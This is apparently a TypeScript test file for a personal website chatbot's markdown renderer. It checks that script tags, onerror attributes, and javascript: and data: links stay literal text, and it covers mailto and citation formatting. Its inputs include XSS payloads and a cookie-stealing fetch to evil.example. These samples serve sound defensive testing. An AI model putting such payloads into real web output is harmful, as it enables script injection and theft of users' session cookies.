/**
 * Safety and structure tests for the chat answer renderer.
 * The renderer must keep model text as text and must not create executable markup.
 */

import { strict as assert } from 'node:assert';
import { describe, it } from 'node:test';

import {
  formatCitationLabel,
  isSafeChatUrl,
  isSafeHttpUrl,
  isSafeMailtoUrl,
  mountMarkdown,
  parseMarkdown,
  safeLinkAttributes,
  type BlockNode,
  type InlineNode,
} from '../../src/components/chatbot/render.ts';

const ALLOWED = new Set([
  'p',
  'heading',
  'ul',
  'ol',
  'pre',
  'text',
  'br',
  'code',
  'strong',
  'em',
  'link',
]);

function inspect(blocks: BlockNode[]): { types: string[]; text: string; hrefs: string[] } {
  const types: string[] = [];
  const text: string[] = [];
  const hrefs: string[] = [];

  const walkInline = (nodes: InlineNode[]) => {
    for (const node of nodes) {
      types.push(node.type);
      assert.ok(ALLOWED.has(node.type));
      if (node.type === 'text' || node.type === 'code') text.push(node.text);
      if (node.type === 'link') {
        hrefs.push(node.href);
        text.push(node.text);
        assert.equal(isSafeChatUrl(node.href), true);
      }
      if (node.type === 'strong' || node.type === 'em') walkInline(node.children);
    }
  };

  for (const block of blocks) {
    types.push(block.type);
    assert.ok(ALLOWED.has(block.type));
    if (block.type === 'pre') text.push(block.text);
    else if (block.type === 'p' || block.type === 'heading') walkInline(block.children);
    else for (const item of block.items) walkInline(item);
  }

  return { types, text: text.join(''), hrefs };
}

class StubNode {
  tag: string;
  className = '';
  href = '';
  target = '';
  rel = '';
  children: StubNode[] = [];
  ownerDocument: StubDoc;
  private text = '';

  constructor(doc: StubDoc, tag: string) {
    this.ownerDocument = doc;
    this.tag = tag;
  }

  set textContent(value: string) {
    this.text = value;
    this.children = [];
  }

  get textContent(): string {
    if (this.children.length === 0) return this.text;
    return this.children.map((child) => child.textContent).join('');
  }

  getAttribute(name: string): string {
    if (name === 'href') return this.href;
    if (name === 'target') return this.target;
    if (name === 'rel') return this.rel;
    return '';
  }

  setAttribute(): void {}

  appendChild(node: StubNode): StubNode {
    if (node.tag === '#fragment') {
      for (const child of [...node.children]) this.appendChild(child);
      node.children = [];
      return node;
    }
    this.children.push(node);
    return node;
  }

  matches(selector: string): boolean {
    return selector === 'a' ? this.tag === 'a' : this.tag === selector;
  }

  querySelectorAll(selector: string): StubNode[] {
    const found: StubNode[] = [];
    for (const child of this.children) {
      if (child.matches(selector)) found.push(child);
      found.push(...child.querySelectorAll(selector));
    }
    return found;
  }
}

class StubDoc {
  createElement(tag: string): StubNode {
    return new StubNode(this, tag);
  }

  createTextNode(text: string): StubNode {
    const node = new StubNode(this, '#text');
    node.textContent = text;
    return node;
  }

  createDocumentFragment(): StubNode {
    return new StubNode(this, '#fragment');
  }
}

describe('parseMarkdown', () => {
  it('splits blank lines into paragraphs and keeps single line breaks', () => {
    const blocks = parseMarkdown('First paragraph.\n\nSecond line\ncontinues');
    assert.equal(blocks.length, 2);
    assert.equal(blocks[0]?.type, 'p');
    assert.equal(blocks[1]?.type, 'p');
    if (blocks[1]?.type === 'p') {
      assert.ok(blocks[1].children.some((node) => node.type === 'br'));
    }
  });

  it('renders headings, lists, bold text, and inline code', () => {
    const blocks = parseMarkdown(
      [
        'Zaid has published work in a few venues.',
        '',
        '## Publications',
        '',
        '- **CAM-PoEm** in `Array`',
        '- Feature-envy detection at ICECTE',
        '',
        '1. Read the abstract',
        '2. Check the source',
        '',
        '2026. This year is not a list item.',
      ].join('\n'),
    );

    assert.deepEqual(
      blocks.map((block) => block.type),
      ['p', 'heading', 'ul', 'ol', 'p'],
    );
    const inspected = inspect(blocks);
    assert.ok(inspected.types.includes('strong'));
    assert.ok(inspected.types.includes('code'));
    assert.match(inspected.text, /2026\. This year is not a list item/);
    if (blocks[1]?.type === 'heading') assert.equal(blocks[1].level, 2);
    if (blocks[2]?.type === 'ul') assert.equal(blocks[2].items.length, 2);
  });

  it('treats a short bold line as a heading and keeps fenced code literal', () => {
    const blocks = parseMarkdown('**Publications**\n\n```\n<script>alert(1)</script>\n```');
    assert.equal(blocks[0]?.type, 'heading');
    assert.equal(blocks[1]?.type, 'pre');
    if (blocks[1]?.type === 'pre') {
      assert.match(blocks[1].text, /<script>alert\(1\)<\/script>/);
    }
  });

  it('does not turn hostile markup or unsafe links into structure', () => {
    const samples = [
      '<script>alert(1)</script>',
      '<img src=x onerror="alert(1)">',
      '<a href="javascript:alert(1)">click</a>',
      '[click](javascript:alert(1))',
      '[click](JavaScript:alert(1))',
      '[click](data:text/html,<script>alert(1)</script>)',
      '[click](https://example.com" onmouseover="alert(1))',
      '[x](https://user:pass@example.com/secret)',
      '[x](javascript:alert(1)//https://example.com)',
      'See [CAM-PoEm](https://doi.org/10.1016/j.array.2026.101419).',
    ];

    for (const sample of samples) {
      const result = inspect(parseMarkdown(sample));
      for (const href of result.hrefs) {
        assert.equal(href.startsWith('http://') || href.startsWith('https://'), true);
        assert.equal(/javascript:|data:/i.test(href), false);
      }
      assert.equal(result.types.includes('script' as never), false);
    }

    const attack = inspect(parseMarkdown('<script>alert(1)</script>'));
    assert.match(attack.text, /<script>alert\(1\)<\/script>/);
    assert.deepEqual(attack.hrefs, []);

    const doi = inspect(
      parseMarkdown('See [CAM-PoEm](https://doi.org/10.1016/j.array.2026.101419).'),
    );
    assert.deepEqual(doi.hrefs, ['https://doi.org/10.1016/j.array.2026.101419']);

    const mixed = inspect(
      parseMarkdown('[bad](javascript:alert(1)) and [paper](https://doi.org/10.1016/j.array.2026.101419).'),
    );
    assert.deepEqual(mixed.hrefs, ['https://doi.org/10.1016/j.array.2026.101419']);
    assert.match(mixed.text, /\[bad\]\(javascript:alert\(1\)\)/);

    const parenthetical = inspect(
      parseMarkdown('[wiki](https://en.wikipedia.org/wiki/Foo_(bar))'),
    );
    assert.deepEqual(parenthetical.hrefs, ['https://en.wikipedia.org/wiki/Foo_(bar)']);
  });

  it('turns a bare email address and a bare https URL into links', () => {
    const email = inspect(parseMarkdown('You can reach him at his professional email: zaidrehman3103@gmail.com.'));
    assert.deepEqual(email.hrefs, ['mailto:zaidrehman3103@gmail.com']);
    assert.match(email.text, /zaidrehman3103@gmail\.com/);

    const site = inspect(
      parseMarkdown('LinkedIn at https://www.linkedin.com/in/zaidrehmann/ today.'),
    );
    assert.deepEqual(site.hrefs, ['https://www.linkedin.com/in/zaidrehmann/']);
    assert.match(site.text, /today/);

    const already = inspect(
      parseMarkdown('Write to [zaidrehman3103@gmail.com](mailto:zaidrehman3103@gmail.com).'),
    );
    assert.deepEqual(already.hrefs, ['mailto:zaidrehman3103@gmail.com']);
  });

  it('renders a mailto link and rejects unsafe or empty targets', () => {
    const linked = inspect(parseMarkdown('Email [Zaid](mailto:zaidrehman3103@gmail.com) about the paper.'));
    assert.deepEqual(linked.hrefs, ['mailto:zaidrehman3103@gmail.com']);

    const spaced = inspect(parseMarkdown('[email]( mailto:zaidrehman3103@gmail.com )'));
    assert.deepEqual(spaced.hrefs, ['mailto:zaidrehman3103@gmail.com']);

    assert.equal(isSafeMailtoUrl('mailto:zaidrehman3103@gmail.com'), true);
    assert.equal(isSafeHttpUrl('https://zaidrehman.vercel.app'), true);
    assert.equal(isSafeChatUrl('https://example.com/paper'), true);
    assert.equal(isSafeMailtoUrl('mailto:not-an-email'), false);
    assert.equal(isSafeMailtoUrl('mailto:person@example.com?subject=Hello'), false);
    assert.equal(isSafeHttpUrl('https://'), false);
    assert.equal(isSafeHttpUrl('http://'), false);
    assert.equal(isSafeChatUrl(''), false);
    assert.equal(isSafeChatUrl('javascript:alert(1)'), false);
    assert.equal(isSafeChatUrl('data:text/html,hi'), false);
    assert.deepEqual(safeLinkAttributes('mailto:zaidrehman3103@gmail.com'), {
      href: 'mailto:zaidrehman3103@gmail.com',
      target: '_blank',
      rel: 'noopener noreferrer',
    });

    const missing = inspect(parseMarkdown('Write to [Zaid]() today.'));
    assert.deepEqual(missing.hrefs, []);
    assert.match(missing.text, /\[Zaid\]\(\)/);

    const malformed = inspect(parseMarkdown('See [the site](https://) please.'));
    assert.deepEqual(malformed.hrefs, []);
  });

  it('mounts https and mailto anchors with a new tab and noreferrer', () => {
    const doc = new StubDoc();
    const host = doc.createElement('div');
    mountMarkdown(
      host as unknown as HTMLElement,
      'Reach him at [zaidrehman3103@gmail.com](mailto:zaidrehman3103@gmail.com) or on [LinkedIn](https://www.linkedin.com/in/zaidrehmann/).',
    );
    const anchors = host.querySelectorAll('a');
    assert.equal(anchors.length, 2);
    assert.equal(anchors[0]?.getAttribute('href'), 'mailto:zaidrehman3103@gmail.com');
    assert.equal(anchors[1]?.getAttribute('href'), 'https://www.linkedin.com/in/zaidrehmann/');
    for (const anchor of anchors) {
      assert.equal(anchor.getAttribute('target'), '_blank');
      assert.equal(anchor.getAttribute('rel'), 'noopener noreferrer');
    }

    const hostile = doc.createElement('div');
    mountMarkdown(hostile as unknown as HTMLElement, 'Do not [click](javascript:alert(1)).');
    assert.equal(hostile.querySelectorAll('a').length, 0);
    assert.match(hostile.textContent, /javascript:alert\(1\)/);
  });

  it('accepts a trimmed https link and rejects protocol tricks', () => {
    const linked = inspect(parseMarkdown('[site]( https://example.com/paper )'));
    assert.deepEqual(linked.hrefs, ['https://example.com/paper']);
    assert.equal(isSafeHttpUrl('javascript:alert(1)'), false);
    assert.equal(isSafeHttpUrl('//example.com'), false);
    assert.equal(safeLinkAttributes('data:text/html,hi'), null);
    assert.deepEqual(safeLinkAttributes('https://example.com/a'), {
      href: 'https://example.com/a',
      target: '_blank',
      rel: 'noopener noreferrer',
    });
  });
});

describe('formatCitationLabel', () => {
  it('keeps a page reference that is already in the label', () => {
    assert.equal(
      formatCitationLabel({ citation_label: 'CAM-PoEm Paper, page 4', page_start: 4 }),
      'CAM-PoEm Paper, page 4',
    );
  });

  it('adds a page or page range when the label does not mention one', () => {
    assert.equal(
      formatCitationLabel({ citation_label: 'Methods', page_start: 5 }),
      'Methods, page 5',
    );
    assert.equal(
      formatCitationLabel({ title: 'Notes', page_start: 2, page_end: 4 }),
      'Notes, pages 2–4',
    );
  });

  it('falls back when the source has no label', () => {
    assert.equal(formatCitationLabel({}), 'Source');
  });
});

// ── LLM-answer injection regression ───────────────────────────────────────────

describe('LLM answer injection safety', () => {
  it('a model answer containing a script tag renders the tag as literal text, not a node', () => {
    // If a model echoes injected content, the renderer must not create
    // executable markup. The script tag becomes text content, not an element.
    const attack = inspect(parseMarkdown('<script>document.cookie="x=1"</script>'));
    assert.ok(!attack.types.includes('script' as never));
    assert.match(attack.text, /<script>/);
    assert.deepEqual(attack.hrefs, []);
  });

  it('a model answer containing a javascript: link does not produce a rendered href', () => {
    const attack = inspect(
      parseMarkdown('[click here](javascript:fetch("https://evil.example/steal?q="+document.cookie))'),
    );
    assert.ok(!attack.hrefs.some((h) => /javascript:/i.test(h)));
    // The raw markdown is kept as text since the href is unsafe
    assert.match(attack.text, /click here/);
  });

  it('mixed hostile and legitimate content in one answer keeps only the safe link', () => {
    const mixed = inspect(
      parseMarkdown(
        '[bad](javascript:alert(1)) and [paper](https://doi.org/10.1016/j.array.2026.101419).',
      ),
    );
    assert.deepEqual(mixed.hrefs, ['https://doi.org/10.1016/j.array.2026.101419']);
    // The unsafe link text is still visible, just not as a hyperlink
    assert.match(mixed.text, /\[bad\]/);
  });
});
